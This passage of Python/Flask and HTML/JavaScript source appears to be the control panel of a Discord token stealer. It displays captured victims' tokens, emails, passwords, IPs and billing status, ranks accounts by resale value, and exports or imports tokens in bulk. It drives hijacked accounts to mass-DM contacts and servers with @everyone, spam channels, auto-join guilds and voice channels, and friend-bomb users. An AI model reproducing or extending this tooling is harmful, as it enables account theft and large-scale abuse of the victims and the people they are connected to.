<input type="text" class="action-input" id="act-vc-guild" placeholder="Guild ID">
<input type="text" class="action-input" id="act-vc-channel" placeholder="Channel ID">
<button class="action-btn blue" onclick="managerAction('join_voice',{guild_id:gv('act-vc-guild'),channel_id:gv('act-vc-channel')})">Run</button>
<div class="action-status" id="status-join_voice"></div>
</div>
<div class="action-card" id="card-friend_bomb">
<h4>Friend Bomb</h4>
<p>Send friend requests to a user</p>
<input type="text" class="action-input" id="act-friend-user" placeholder="Username">
<button class="action-btn blue" onclick="managerAction('friend_bomb',{username:gv('act-friend-user')})">Run</button>
<div class="action-status" id="status-friend_bomb"></div>
</div>
<div class="action-card" id="card-status_changer">
<h4>Status Changer</h4>
<p>Change custom status on all tokens</p>
<input type="text" class="action-input" id="act-status-text" placeholder="Status text">
<select class="action-select" id="act-status-type">
<option value="online">Online</option>
<option value="idle">Idle</option>
<option value="dnd">Do Not Disturb</option>
<option value="invisible">Invisible</option>
</select>
<button class="action-btn blue" onclick="managerAction('status_changer',{text:gv('act-status-text'),type:gv('act-status-type')})">Run</button>
<div class="action-status" id="status-status_changer"></div>
</div>
<div class="action-card" id="card-nick_changer">
<h4>Nick Changer</h4>
<p>Change nickname in a guild (only tokens in guild)</p>
<input type="text" class="action-input" id="act-nick-guild" placeholder="Guild ID">
<input type="text" class="action-input" id="act-nick-name" placeholder="Nickname">
<button class="action-btn blue" onclick="managerAction('nick_changer',{guild_id:gv('act-nick-guild'),nickname:gv('act-nick-name')})">Run</button>
<div class="action-status" id="status-nick_changer"></div>
</div>
<div class="action-card" id="card-hypesquad">
<h4>HypeSquad</h4>
<p>Change HypeSquad house</p>
<select class="action-select" id="act-hypesquad">
<option value="1">Bravery</option>
<option value="2">Brilliance</option>
<option value="3">Balance</option>
</select>
<button class="action-btn blue" onclick="managerAction('hypesquad',{house:gv('act-hypesquad')})">Run</button>
<div class="action-status" id="status-hypesquad"></div>
</div>
<div class="action-card" id="card-leave_guild">
<h4>Leave Guild</h4>
<p>Leave a guild on all tokens (only tokens in guild)</p>
<input type="text" class="action-input" id="act-leave-guild" placeholder="Guild ID">
<button class="action-btn red" onclick="managerAction('leave_guild',{guild_id:gv('act-leave-guild')})">Run</button>
<div class="action-status" id="status-leave_guild"></div>
</div>
<div class="action-card" id="card-bio_changer">
<h4>Bio Changer</h4>
<p>Change bio on all tokens</p>
<textarea class="action-input" id="act-bio" placeholder="New bio text" style="min-height:60px;resize:vertical"></textarea>
<button class="action-btn blue" onclick="managerAction('bio_changer',{bio:gv('act-bio')})">Run</button>
<div class="action-status" id="status-bio_changer"></div>
</div>
<div class="action-card" id="card-display_name">
<h4>Display Name</h4>
<p>Change display name on all tokens</p>
<input type="text" class="action-input" id="act-display-name" placeholder="Display name">
<button class="action-btn blue" onclick="managerAction('display_name',{name:gv('act-display-name')})">Run</button>
<div class="action-status" id="status-display_name"></div>
</div>
<div class="action-card" id="card-recheck">
<h4>Re-check Tokens</h4>
<p>Verify which tokens are still valid</p>
<button class="action-btn blue" onclick="managerAction('recheck')">Run Check</button>
<div class="action-status" id="status-recheck"></div>
</div>
<div class="action-card" id="card-export">
<h4>Export Tokens</h4>
<p>Download valid tokens as text file</p>
<button class="action-btn green" onclick="managerAction('export')">Export .txt</button>
<div class="action-status" id="status-export"></div>
</div>
<div class="action-card" id="card-copy">
<h4>Copy All</h4>
<p>Copy all valid tokens to clipboard</p>
<button class="action-btn green" onclick="copyAllTokens()">Copy</button>
<div class="action-status" id="status-copy"></div>
</div>
<div class="action-card" id="card-lock_2fa">
<h4>Lock All 2FA</h4>
<p>Enable 2FA on all tokens</p>
<button class="action-btn yellow" onclick="confirmAction('lock_2fa','Enable 2FA on all tokens?')">Lock</button>
<div class="action-status" id="status-lock_2fa"></div>
</div>
<div class="action-card" style="grid-column:1/-1" id="card-import">
<h4>Import Tokens</h4>
<p>Paste tokens separated by newlines</p>
<textarea class="import-area" id="import-tokens-text" placeholder="token1&#10;token2&#10;token3"></textarea>
<button class="action-btn green" onclick="importTokens()">Import</button>
<div class="action-status" id="status-import"></div>
</div>
</div>
</div>
</div>

<!-- Confirm dialog -->
<div class="confirm-overlay" id="confirm-overlay">
<div class="confirm-box">
<h3>Confirm Action</h3>
<p id="confirm-text"></p>
<div class="btns">
<button class="action-btn blue" id="confirm-yes" onclick="doConfirmedAction()">Yes, proceed</button>
<button class="action-btn red" onclick="hideConfirm()">Cancel</button>
</div>
</div>
</div>

<script>
var IDENT = '{{IDENTIFIER}}';
var TOKEN_DATA = {{TOKEN_DATA_JSON}};
var _statsRange = 'all';

// ── Tabs ──
document.querySelectorAll('.tab').forEach(function(tab){
    tab.addEventListener('click',function(){
        document.querySelectorAll('.tab').forEach(function(t){t.classList.remove('active')});
        document.querySelectorAll('.panel').forEach(function(p){p.classList.remove('active')});
        tab.classList.add('active');
        document.getElementById('panel-'+tab.dataset.tab).classList.add('active');
    });
});

// ── Helpers ──
function gv(id){return document.getElementById(id).value}
function esc(s){var d=document.createElement('div');d.textContent=String(s);return d.innerHTML}

// ── Token card rendering ──
function renderTokenCard(t, showToken){
    var uname = t.display_name || t.username || '?';
    var uid = t.user_id || '?';
    var first = uname ? uname[0].toUpperCase() : '?';
    var av = t.avatar_url
        ? '<img src="'+esc(t.avatar_url)+'" alt="">'
        : esc(first);
    var badges = '';
    if(t.nitro){
        var ntMap = {0:'',1:'Classic',2:'Nitro',3:'Basic',4:'Opal',5:'Emerald',6:'Diamond'};
        var nt = ntMap[t.nitro_type||0]||'Nitro';
        badges += '<span class="badge nitro">'+(nt||'Nitro')+'</span>';
    }
    if(t.has_billing) badges += '<span class="badge billing">Billing</span>';
    if(t.mfa) badges += '<span class="badge mfa">2FA</span>';
    if(t.phone && t.phone!=='N/A') badges += '<span class="badge phone">Phone</span>';
    var details = '';
    var fields = [['Email','email'],['Phone','phone'],['Password','password'],
        ['IP','ip'],['Guilds','guilds_count'],['Friends','friend_count']];
    for(var i=0;i<fields.length;i++){
        var lbl=fields[i][0], key=fields[i][1], val=t[key];
        if(val && val!=='N/A' && val!=='?' && val!==0)
            details += '<div class="lbl">'+esc(lbl)+'</div><div class="val">'+esc(val)+'</div>';
    }
    if(t.captured_at){
        try{
            var dt=new Date(t.captured_at);
            if(!isNaN(dt.getTime())){
                var mo=['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'];
                details+='<div class="lbl">Captured</div><div class="val">'+mo[dt.getMonth()]+' '+dt.getDate()+', '+
                    ('0'+dt.getHours()).slice(-2)+':'+('0'+dt.getMinutes()).slice(-2)+'</div>';
            }
        }catch(e){}
    }
    var tokenDisplay = showToken ? esc(t.token||'?') : '\\u2022\\u2022\\u2022\\u2022\\u2022\\u2022\\u2022\\u2022';
    return '<div class="token-card">'+
        '<div class="user-row"><div class="avatar">'+av+'</div>'+
        '<div><div class="uname">'+esc(uname)+'</div><div class="uid">'+esc(uid)+'</div></div></div>'+
        '<div class="details">'+details+'</div>'+
        '<div class="badge-row">'+badges+'</div>'+
        '<div class="token-str" title="Click to copy">'+tokenDisplay+'</div></div>';
}

function isOgUsername(name){
    if(!name) return false;
    var n = name.toLowerCase();
    return n.length >= 2 && n.length <= 4 && /^[a-z]+$/.test(n);
}
function snowflakeToDate(id){
    if(!id) return 0;
    try{ return Number(BigInt(id) >> 22n) + 1420070400000; }catch(e){ return 0; }
}
function sortTokens(tokens, sortBy){
    var arr = tokens.slice();
    switch(sortBy){
        case 'nitro': arr.sort(function(a,b){ return (b.nitro?1:0)-(a.nitro?1:0); }); break;
        case 'billing': arr.sort(function(a,b){ return (b.has_billing?1:0)-(a.has_billing?1:0); }); break;
        case 'newly_grabbed': arr.sort(function(a,b){
            var da=a.captured_at?new Date(a.captured_at).getTime():0;
            var db=b.captured_at?new Date(b.captured_at).getTime():0; return db-da; }); break;
        case 'early_supporter': arr.sort(function(a,b){ return ((b.badges||0)&512?1:0)-((a.badges||0)&512?1:0); }); break;
        case 'og_username': arr.sort(function(a,b){
            var ao=isOgUsername(a.username)?1:0, bo=isOgUsername(b.username)?1:0;
            if(ao!==bo) return bo-ao;
            if(ao&&bo) return (a.username||'').length-(b.username||'').length; return 0; }); break;
        case 'creation_date': arr.sort(function(a,b){ return snowflakeToDate(a.user_id)-snowflakeToDate(b.user_id); }); break;
    }
    return arr;
}

function renderGrid(tokens, containerId, showToken){
    var el = document.getElementById(containerId);
    if(!tokens.length){
        el.className = '';
        el.innerHTML = '<div class="empty-state"><div class="icon">'+(showToken?'\\ud83d\\udced':'\\ud83d\\uddd1\\ufe0f')+'</div><p>'+
            (showToken?'No valid tokens yet.':'No invalid tokens.')+'</p></div>';
        return;
    }
    el.className = 'token-grid';
    var html = '';
    for(var i=0;i<tokens.length;i++) html += renderTokenCard(tokens[i], showToken);
    el.innerHTML = html;
    el.querySelectorAll('.token-str').forEach(function(s){
        s.addEventListener('click',function(){
            navigator.clipboard.writeText(s.textContent.trim());
            var orig=s.style.borderColor;
            s.style.borderColor='#22c55e';
            setTimeout(function(){s.style.borderColor=orig},800);
        });
    });
}

// ── Stats with time filter ──
function filterByRange(tokens, range){
    if(range==='all') return tokens;
    var now=Date.now();
    var ms={hour:3600000,day:86400000,week:604800000};
    var cutoff=now-(ms[range]||0);
    return tokens.filter(function(t){
        if(!t.captured_at) return false;
        return new Date(t.captured_at).getTime()>=cutoff;
    });
}
function setStatsRange(range){
    _statsRange=range;
    document.querySelectorAll('.sf-btn').forEach(function(b){b.classList.remove('active')});
    document.querySelector('.sf-btn[data-range="'+range+'"]').classList.add('active');
    updateStats();
}
function updateStats(){
    var v=filterByRange(TOKEN_DATA.valid||[],_statsRange);
    var inv=filterByRange(TOKEN_DATA.invalid||[],_statsRange);
    document.getElementById('stat-valid').textContent=v.length;
    document.getElementById('stat-invalid').textContent=inv.length;
    document.getElementById('stat-nitro').textContent=v.filter(function(t){return t.nitro}).length;
    document.getElementById('stat-billing').textContent=v.filter(function(t){return t.has_billing}).length;
}

function renderAll(){
    var vs=document.getElementById('sort-valid').value;
    var is_=document.getElementById('sort-invalid').value;
    renderGrid(sortTokens(TOKEN_DATA.valid||[],vs),'valid-grid',true);
    renderGrid(sortTokens(TOKEN_DATA.invalid||[],is_),'invalid-grid',false);
    updateStats();
}
renderAll();

// ── Save config ──
function saveConfig(){
    var data={
        webhook:document.getElementById('cfg-webhook').value,
        dm_message:document.getElementById('cfg-dm-message').value
    };
    fetch('/'+IDENT+'/config',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(data)}).then(function(r){return r.json()}).then(function(j){
        if(j.ok){
            var msg=document.getElementById('save-msg');
            msg.classList.add('show');
            setTimeout(function(){msg.classList.remove('show')},2000);
        }
    });
}

// ── Live polling ──
function fetchTokensLive(){
    fetch('/'+IDENT+'/tokens_json').then(function(r){return r.json()}).then(function(data){
        if(data.valid!==undefined){
            TOKEN_DATA.valid=data.valid;
            TOKEN_DATA.invalid=data.invalid;
            renderAll();
        }
    }).catch(function(){});
}

// ── Per-card status display ──
function showCardStatus(action, html){
    var el=document.getElementById('status-'+action);
    if(el){ el.style.display='block'; el.innerHTML=html; }
}
function clearCardStatus(action){
    var el=document.getElementById('status-'+action);
    if(el){ el.style.display='none'; el.innerHTML=''; }
}

// ── Manager actions ──
var _pendingAction='';
var _pollTimer=null;

function pollStatus(){
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({action:'status'})}).then(function(r){return r.json()}).then(function(j){
        if(!j.action) { _pollTimer=null; return; }
        var s='<span class="s-prog">'+esc(j.action.replace(/_/g,' '))+': '+j.done+'/'+j.total+'</span>';
        if(j.success!==undefined) s+=' &mdash; <span class="s-ok">'+j.success+' ok</span>';
        if(j.errors) s+=' <span class="s-fail">'+j.errors+' fail</span>';
        if(j.skipped) s+=' <span class="s-skip">'+j.skipped+' skipped</span>';
        if(j.running){
            showCardStatus(j.action, s);
            fetchTokensLive();
            _pollTimer=setTimeout(pollStatus,2000);
        } else {
            s=s.replace('s-prog','s-ok');
            showCardStatus(j.action, s+' \\u2714');
            _pollTimer=null;
            fetchTokensLive();
        }
    });
}

function managerAction(action,extra){
    showCardStatus(action,'<span class="s-prog">Starting...</span>');
    var body={action:action};
    if(extra){Object.keys(extra).forEach(function(k){body[k]=extra[k]})}
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(body)}).then(function(r){return r.json()}).then(function(j){
        if(j.download){
            showCardStatus(action,'<span class="s-ok">'+esc(j.message||'Done')+'</span>');
            var blob=new Blob([j.download],{type:'text/plain'});
            var a=document.createElement('a');
            a.href=URL.createObjectURL(blob);
            a.download='tokens_'+IDENT+'.txt';
            a.click();
        } else if(j.reload){
            showCardStatus(action,'<span class="s-ok">'+esc(j.message||'Done')+'</span>');
            fetchTokensLive();
        } else {
            showCardStatus(action,'<span class="s-prog">'+esc(j.message||'Running...')+'</span>');
            if(_pollTimer) clearTimeout(_pollTimer);
            _pollTimer=setTimeout(pollStatus,2000);
        }
    });
}

function copyAllTokens(){
    var tokens=TOKEN_DATA.valid||[];
    var text=tokens.map(function(t){return t.token}).join('\\n');
    navigator.clipboard.writeText(text);
    showCardStatus('copy','<span class="s-ok">Copied '+tokens.length+' tokens</span>');
}

function importTokens(){
    var text=document.getElementById('import-tokens-text').value.trim();
    if(!text) return;
    var tokens=text.split('\\n').map(function(t){return t.trim()}).filter(function(t){return t.length>0});
    managerAction('import',{tokens:tokens});
}

function confirmAction(action,text){
    _pendingAction=action;
    document.getElementById('confirm-text').textContent=text;
    document.getElementById('confirm-overlay').style.display='flex';
}
function hideConfirm(){document.getElementById('confirm-overlay').style.display='none';_pendingAction=''}
function doConfirmedAction(){hideConfirm();managerAction(_pendingAction)}
</script>
</body></html>'''


# ━━━━━━━━━━━━ Token card HTML builder ━━━━━━━━━━━━
def _token_card_html(t, show_token=True):
    avatar = t.get('avatar_url', '')
    uname = t.get('display_name') or t.get('username') or '?'
    uid = t.get('user_id', '?')
    first = uname[0].upper() if uname else '?'
    if avatar:
        av = f'<img src="{avatar}" alt="">'
    else:
        av = first
    badges_html = ''
    if t.get('nitro'):
        nt = {0: '', 1: 'Classic', 2: 'Nitro', 3: 'Basic', 4: 'Opal', 5: 'Emerald', 6: 'Diamond'}.get(t.get('nitro_type', 0), 'Nitro')
        badges_html += f'<span class="badge nitro">{nt or "Nitro"}</span>'
    if t.get('has_billing'):
        badges_html += '<span class="badge billing">Billing</span>'
    if t.get('mfa'):
        badges_html += '<span class="badge mfa">2FA</span>'
    if t.get('phone') and t['phone'] != 'N/A':
        badges_html += '<span class="badge phone">Phone</span>'

    import html as _h
    token_display = _h.escape(t.get('token', '?')) if show_token else '••••••••'
    details = ''
    for lbl, key in [('Email', 'email'), ('Phone', 'phone'), ('Password', 'password'),
                     ('IP', 'ip'), ('Guilds', 'guilds_count'), ('Friends', 'friend_count')]:
        val = t.get(key, '')
        if val and val != 'N/A' and val != '?' and val != 0:
            details += f'<div class="lbl">{lbl}</div><div class="val">{_h.escape(str(val))}</div>'

    captured = t.get('captured_at', '')
    if captured:
        try:
            dt = datetime.fromisoformat(captured)
            details += f'<div class="lbl">Captured</div><div class="val">{dt.strftime("%b %d, %H:%M")}</div>'
        except:
            pass

    return f'''<div class="token-card">
<div class="user-row">
<div class="avatar">{av}</div>
<div><div class="uname">{_h.escape(uname)}</div><div class="uid">{_h.escape(str(uid))}</div></div>
</div>
<div class="details">{details}</div>
<div class="badge-row">{badges_html}</div>
<div class="token-str" title="Click to copy">{token_display}</div>
</div>'''


# ━━━━━━━━━━━━ Routes ━━━━━━━━━━━━

@app.route('/')
def index():
    if 'username' in session:
        user = _get_user(session['username'])
        if user:
            return redirect(f'/{user["identifier"]}')
    return redirect('/login')


@app.route('/login', methods=['GET', 'POST'])
def login():
    error = ''
    if request.method == 'POST':
        username = request.form.get('username', '').strip()
        password = request.form.get('password', '')
        user = _get_user(username)
        if user and user.get('password') == password:
            session.permanent = True
            session['username'] = username
            session['identifier'] = str(user['identifier'])
            return redirect(f'/{user["identifier"]}')
        error = '<div class="error">Invalid username or password</div>'
    page = _LOGIN_PAGE.replace('{{ERROR}}', error)
    return make_response(page)


@app.route('/logout')
def logout():
    session.clear()
    return redirect('/login')


@app.route('/<identifier>')
@login_required
def dashboard(identifier):
    # User can only access their own identifier
    if session.get('identifier') != str(identifier):
        return make_response('Access denied.', 403)

    import html as _h
    cfg = _load_config(identifier)
    tkns = _load_tokens(identifier)
    valid = tkns.get('valid', [])
    invalid = tkns.get('invalid', [])
    billing_count = sum(1 for t in valid if t.get('has_billing'))
    nitro_count = sum(1 for t in valid if t.get('nitro'))

    # Embed token data as JSON for client-side rendering
    def _safe_token(t):
        return {k: v for k, v in t.items() if k not in ('backup_codes', 'totp_secret', 'id', 'identifier')}

    token_data_json = json.dumps({'valid': [_safe_token(t) for t in valid],
                                   'invalid': [_safe_token(t) for t in invalid]})
    # Prevent </script> injection in JSON
    token_data_json = token_data_json.replace('</', '<\\/')

    page = _DASHBOARD_PAGE
    page = page.replace('{{IDENTIFIER}}', _h.escape(str(identifier)))
    page = page.replace('{{USERNAME}}', _h.escape(session.get('username', '?')))
    page = page.replace('{{VALID_COUNT}}', str(len(valid)))
    page = page.replace('{{INVALID_COUNT}}', str(len(invalid)))
    page = page.replace('{{NITRO_COUNT}}', str(nitro_count))
    page = page.replace('{{BILLING_COUNT}}', str(billing_count))
    page = page.replace('{{TOKEN_DATA_JSON}}', token_data_json)
    page = page.replace('{{CFG_WEBHOOK}}', _h.escape(cfg.get('webhook', '')))
    page = page.replace('{{CFG_DM_MESSAGE}}', _h.escape(cfg.get('dm_message', '')))
    return make_response(page)


@app.route('/<identifier>/config', methods=['POST'])
@login_required
def save_config_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    data = request.get_json(force=True)
    cfg = _load_config(identifier)
    for key in ('webhook', 'dm_message'):
        if key in data:
            cfg[key] = str(data[key])
    _save_config(identifier, cfg)
    return jsonify({'ok': True})


@app.route('/<identifier>/tokens_json')
@login_required
def tokens_json_route(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    tkns = _load_tokens(identifier)
    valid = tkns.get('valid', [])
    invalid = tkns.get('invalid', [])
    def _safe(t):
        return {k: v for k, v in t.items() if k not in ('backup_codes', 'totp_secret', 'id', 'identifier')}
    return jsonify({
        'valid': [_safe(t) for t in valid],
        'invalid': [_safe(t) for t in invalid],
    })


@app.route('/<identifier>/action', methods=['POST'])
@login_required
def manager_action(identifier):
    if session.get('identifier') != str(identifier):
        return jsonify({'error': 'denied'}), 403
    data = request.get_json(force=True)
    action = data.get('action', '')
    tkns = _load_tokens(identifier)

    if action == 'export':
        lines = []
        for t in tkns.get('valid', []):
            u = t.get('username', '')
            e = t.get('email', '')
            tok = t.get('token', '')
            lines.append(f'{u}:{e}:{tok}' if u else tok)
        return jsonify({'ok': True, 'download': '\n'.join(lines), 'message': f'Exported {len(lines)} tokens'})

    elif action == 'recheck':
        valid = tkns.get('valid', [])
        total = len(valid)
        if not total:
            return jsonify({'ok': True, 'message': 'No valid tokens to check'})

        def _recheck_worker():
            _set_status(identifier, 'recheck', 0, total, 0, success=0)
            still_valid = []
            now_invalid = list(tkns.get('invalid', []))
            done = 0
            errors = 0
            success = 0

            def _check_one(t):
                nonlocal done, errors, success
                tok = t.get('token', '')
                info = _fetch_token_info(tok)
                if info is None:
                    # Token dead — keep ALL existing data, just move to invalid
                    now_invalid.append(t)
                elif info:
                    t.update(info)
                    still_valid.append(t)
                    success += 1
                else:
                    errors += 1
                    still_valid.append(t)
                done += 1
                _set_status(identifier, 'recheck', done, total, errors, success=success)

            with ThreadPoolExecutor(max_workers=10) as pool:
                pool.map(_check_one, valid)

            tkns['valid'] = still_valid
            tkns['invalid'] = now_invalid
            _save_tokens(identifier, tkns)
            _set_status(identifier, 'recheck', done, total, errors, running=False, success=success)

        _action_pool.submit(_recheck_worker)
        return jsonify({'ok': True, 'message': f'Re-checking {total} tokens...'})

    elif action == 'import':
        raw_tokens = data.get('tokens', [])
        if not isinstance(raw_tokens, list):
            return jsonify({'error': 'invalid tokens'}), 400
        existing = {t.get('token') for t in tkns.get('valid', [])}
        existing.update(t.get('token') for t in tkns.get('invalid', []))
        new_entries = []
        for tok in raw_tokens:
            tok = str(tok).strip()
            if tok and tok not in existing:
                entry = {
                    'token': tok, 'user_id': '', 'username': '', 'display_name': '',
                    'email': '', 'phone': '', 'password': '', 'ip': '', 'avatar_url': '',
                    'nitro': False, 'nitro_type': 0, 'mfa': False, 'has_billing': False,
                    'billing_type': '', 'guilds_count': 0, 'friend_count': 0, 'badges': 0,
                    'verified': False, 'captured_at': datetime.now(timezone.utc).isoformat(),
                }
                tkns['valid'].append(entry)
                new_entries.append(entry)
                existing.add(tok)
        _save_tokens(identifier, tkns)
        added = len(new_entries)
        if not added:
            return jsonify({'ok': True, 'message': f'0 new tokens (all duplicates)', 'reload': True})

        # Background: fetch info for each new token with threads
        def _fetch_imported():
            total = len(new_entries)
            _set_status(identifier, 'import', 0, total, 0, success=0)
            done = 0
            errors = 0
            success = 0
            dead = []

            def _do_one(entry):
                nonlocal done, errors, success
                tok = entry['token']
                info = _fetch_token_info(tok)
                if info is None:
                    dead.append(entry)
                elif info:
                    entry.update(info)
                    _upsert_token(identifier, entry, is_valid=True)
                    success += 1
                else:
                    errors += 1
                done += 1
                _set_status(identifier, 'import', done, total, errors, success=success)

            with ThreadPoolExecutor(max_workers=10) as pool:
                pool.map(_do_one, new_entries)

            # Move dead tokens, re-save
            if dead:
                tkns_fresh = _load_tokens(identifier)
                dead_set = {e['token'] for e in dead}
                moved = [t for t in tkns_fresh['valid'] if t['token'] in dead_set]
                tkns_fresh['valid'] = [t for t in tkns_fresh['valid'] if t['token'] not in dead_set]
                tkns_fresh['invalid'].extend(moved)
                _save_tokens(identifier, tkns_fresh)

            _set_status(identifier, 'import', done, total, errors, running=False, success=success)

        _action_pool.submit(_fetch_imported)
        return jsonify({'ok': True, 'message': f'Imported {added} tokens, fetching info...'})

    elif action == 'mass_dm':
        message = data.get('message', '').strip()
        if not message:
            return jsonify({'error': 'Message required'}), 400
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens'})

        def _dm_one(tok, msg):
            # Phase 1: DMs to all open DM channels
            r = _discord_get(tok, '/users/@me/channels')
            if r.status_code != 200:
                return
            channels = [c for c in r.json() if c.get('type') in (1, 3)]
            for ch in channels:
                pr = _discord_post(tok, f'/channels/{ch["id"]}/messages', {'content': msg})
                wait = _handle_rate_limit(pr)
                if wait:
                    time.sleep(wait)
                else:
                    time.sleep(0.8)
            # Phase 2: Guild channels with @everyone
            r2 = _discord_get(tok, '/users/@me/guilds')
            if r2.status_code != 200:
                return
            for guild in r2.json():
                gid = guild['id']
                rc = _discord_get(tok, f'/guilds/{gid}/channels')
                if rc.status_code != 200:
                    continue
                text_chs = [c for c in rc.json() if c.get('type') in (0, 5)]
                for ch in text_chs:
                    pr = _discord_post(tok, f'/channels/{ch["id"]}/messages', {'content': f'@everyone {msg}'})
                    wait = _handle_rate_limit(pr)
                    if wait:
                        if wait > 120:
                            time.sleep(15)
                            break
                        time.sleep(wait)
                    elif pr.status_code == 400:
                        _discord_post(tok, f'/channels/{ch["id"]}/messages', {'content': msg})
                        time.sleep(0.4)
                    else:
                        time.sleep(0.4)

        _run_action_bg_threaded(identifier, 'mass_dm', _dm_one, valid, 10, message)
        return jsonify({'ok': True, 'message': f'Mass DM started on {len(valid)} tokens'})

    elif action == 'channel_spam':
        channel_id = data.get('channel_id', '').strip()
        message = data.get('message', '').strip()
        if not channel_id or not message:
            return jsonify({'error': 'Channel ID and message required'}), 400
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens'})

        def _spam_one(tok, cid, msg):
            for _ in range(50):
                r = _discord_post(tok, f'/channels/{cid}/messages', {'content': msg})
                if r.status_code == 403:
                    break
                wait = _handle_rate_limit(r)
                if wait:
                    time.sleep(wait)
                else:
                    time.sleep(1.0)

        _run_action_bg_threaded(identifier, 'channel_spam', _spam_one, valid, 10, channel_id, message)
        return jsonify({'ok': True, 'message': f'Channel spam started on {len(valid)} tokens'})

    elif action == 'join_guild':
        invite = data.get('invite', '').strip().split('/')[-1]
        if not invite:
            return jsonify({'error': 'Invite code required'}), 400
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens'})

        # Resolve invite to get guild_id for pre-filtering
        def _join_guild_worker():
            total = len(valid)
            skipped = 0
            done = 0
            errors = 0
            success = 0
            _set_status(identifier, 'join_guild', 0, total, 0, success=0, skipped=0)

            # Try to resolve invite guild_id first
            target_gid = None
            try:
                first_tok = valid[0].get('token', '')
                ri = _discord_get(first_tok, f'/invites/{invite}')
                if ri.status_code == 200:
                    target_gid = ri.json().get('guild', {}).get('id')
            except Exception:
                pass

            def _join_one_smart(t):
                nonlocal done, errors, success, skipped
                tok = t.get('token', '')
                if not tok:
                    with threading.Lock():
                        errors += 1; done += 1
                        _set_status(identifier, 'join_guild', done, total, errors, success=success, skipped=skipped)
                    return
                # Skip if already in guild
                if target_gid and _check_guild_membership(tok, target_gid):
                    skipped += 1; done += 1
                    _set_status(identifier, 'join_guild', done, total, errors, success=success, skipped=skipped)
                    return
                try:
                    r = _discord_post(tok, f'/invites/{invite}', {})
                    wait = _handle_rate_limit(r)
                    if wait:
                        time.sleep(wait)
                    else:
                        time.sleep(1.5)
                    if r.status_code == 200:
                        rdata = r.json()
                        gid = rdata.get('guild', {}).get('id')
                        if gid:
                            time.sleep(0.5)
                            ob = _discord_get(tok, f'/guilds/{gid}/onboarding')
                            if ob.status_code == 200:
                                obd = ob.json()
                                prompts = obd.get('prompts', [])
                                if prompts:
                                    responses = []
                                    prompts_seen = {}
                                    responses_seen = {}
                                    for p in prompts:
                                        pid = p['id']
                                        prompts_seen[pid] = True
                                        opts = p.get('options', [])
                                        if p.get('single_select'):
                                            if opts:
                                                oid = opts[0]['id']
                                                responses.append(oid)
                                                responses_seen[oid] = True
                                        else:
                                            for o in opts:
                                                oid = o['id']
                                                responses.append(oid)
                                                responses_seen[oid] = True
                                    _discord_post(tok, f'/guilds/{gid}/onboarding-responses', {
                                        'onboarding_responses': responses,
                                        'onboarding_prompts_seen': prompts_seen,
                                        'onboarding_responses_seen': responses_seen
                                    })
                        success += 1
                    else:
                        errors += 1
                except Exception:
                    errors += 1
                done += 1
                _set_status(identifier, 'join_guild', done, total, errors, success=success, skipped=skipped)

            for t in valid:
                _join_one_smart(t)
            _set_status(identifier, 'join_guild', done, total, errors, running=False, success=success, skipped=skipped)

        _action_pool.submit(_join_guild_worker)
        return jsonify({'ok': True, 'message': f'Joining guild on {len(valid)} tokens'})

    elif action == 'join_voice':
        guild_id = data.get('guild_id', '').strip()
        channel_id = data.get('channel_id', '').strip()
        if not guild_id or not channel_id:
            return jsonify({'error': 'Guild ID and Channel ID required'}), 400
        valid = tkns.get('valid', [])
        if not valid:
            return jsonify({'ok': True, 'message': 'No valid tokens'})

        # Pre-filter: only tokens in the guild
        in_guild = []
        skipped_count = 0
        for t in valid:
            tok = t.get('token', '')
            if tok and _check_guild_membership(tok, guild_id):
                in_guild.append(t)
            else:
                skipped_count += 1
        if not in_guild:
            return jsonify({'ok': True, 'message': f'No tokens in guild (skipped {skipped_count})'})

        def _voice_one(tok, gid, cid):
            import websocket
            try:
                ws = websocket.create_connection(
                    'wss://gateway.discord.gg/?v=9&encoding=json',
                    header={'User-Agent': _UA, 'Origin': 'https://discord.com'},
                    timeout=15
                )
                hello = json.loads(ws.recv())
                hb_interval = hello.get('d', {}).get('heartbeat_interval', 41250) / 1000
                ws.send(json.dumps({
                    'op': 2,
                    'd': {
                        'token': tok,
                        'capabilities': 30717,
                        'properties': {
                            'os': 'Windows', 'browser': 'Chrome', 'device': '',
                            'system_locale': 'en-US', 'browser_user_agent': _UA,
                            'browser_version': '136.0.0.0', 'os_version': '10',
                            'release_channel': 'stable', 'client_build_number': 368827
                        },
                        'presence': {'status': 'online', 'since': 0, 'activities': [], 'afk': False},
                        'compress': False
                    }
                }))
                # Wait for READY
                for _ in range(10):
                    msg = json.loads(ws.recv())
                    if msg.get('t') == 'READY':
                        break
                # Send voice state update
                ws.send(json.dumps({
                    'op': 4,
                    'd': {
                        'guild_id': gid,
                        'channel_id': cid,
                        'self_mute': False,
                        'self_deaf': False,
                        'self_video': False
                    }
                }))
                # Keep alive for 60s
                start = time.time()
                seq = None
                while time.time() - start < 60:
                    ws.settimeout(hb_interval)
                    try:
                        data_ws = json.loads(ws.recv())
                        if data_ws.get('s'):
                            seq = data_ws['s']
                    except Exception:
                        pass
                    ws.send(json.dumps({'op': 1, 'd': seq}))
                    time.sleep(hb_interval)
                ws.close()
            except Exception:
                pass

        _run_action_bg_threaded(identifier, 'join_voice', _voice_one, in_guild, min(len(in_guild), 50), guild_id, channel_id)
        msg = f'Joining voice on {len(in_guild)} tokens (60s)'
        if skipped_count:
            msg += f' — skipped {skipped_count} not in guild'
        return jsonify({'ok': True, 'message': msg})

    elif action == 'friend_bomb':
        username = data.get('username', '').strip()
        if not username:
            return jsonify({'error': 'Username required'}), 400
        valid = tkns.get('valid', [])

        def _friend_one(tok, uname):
            r = _discord_post(tok, '/users/@me/relationships', {'username': uname, 'discriminator': None})
            wait = _handle_rate_limit(r)
            if wait:
                time.sleep(wait)
            else:
                time.sleep(1.0)

        _run_action_bg(identifier, 'friend_bomb', _friend_one, valid, username)
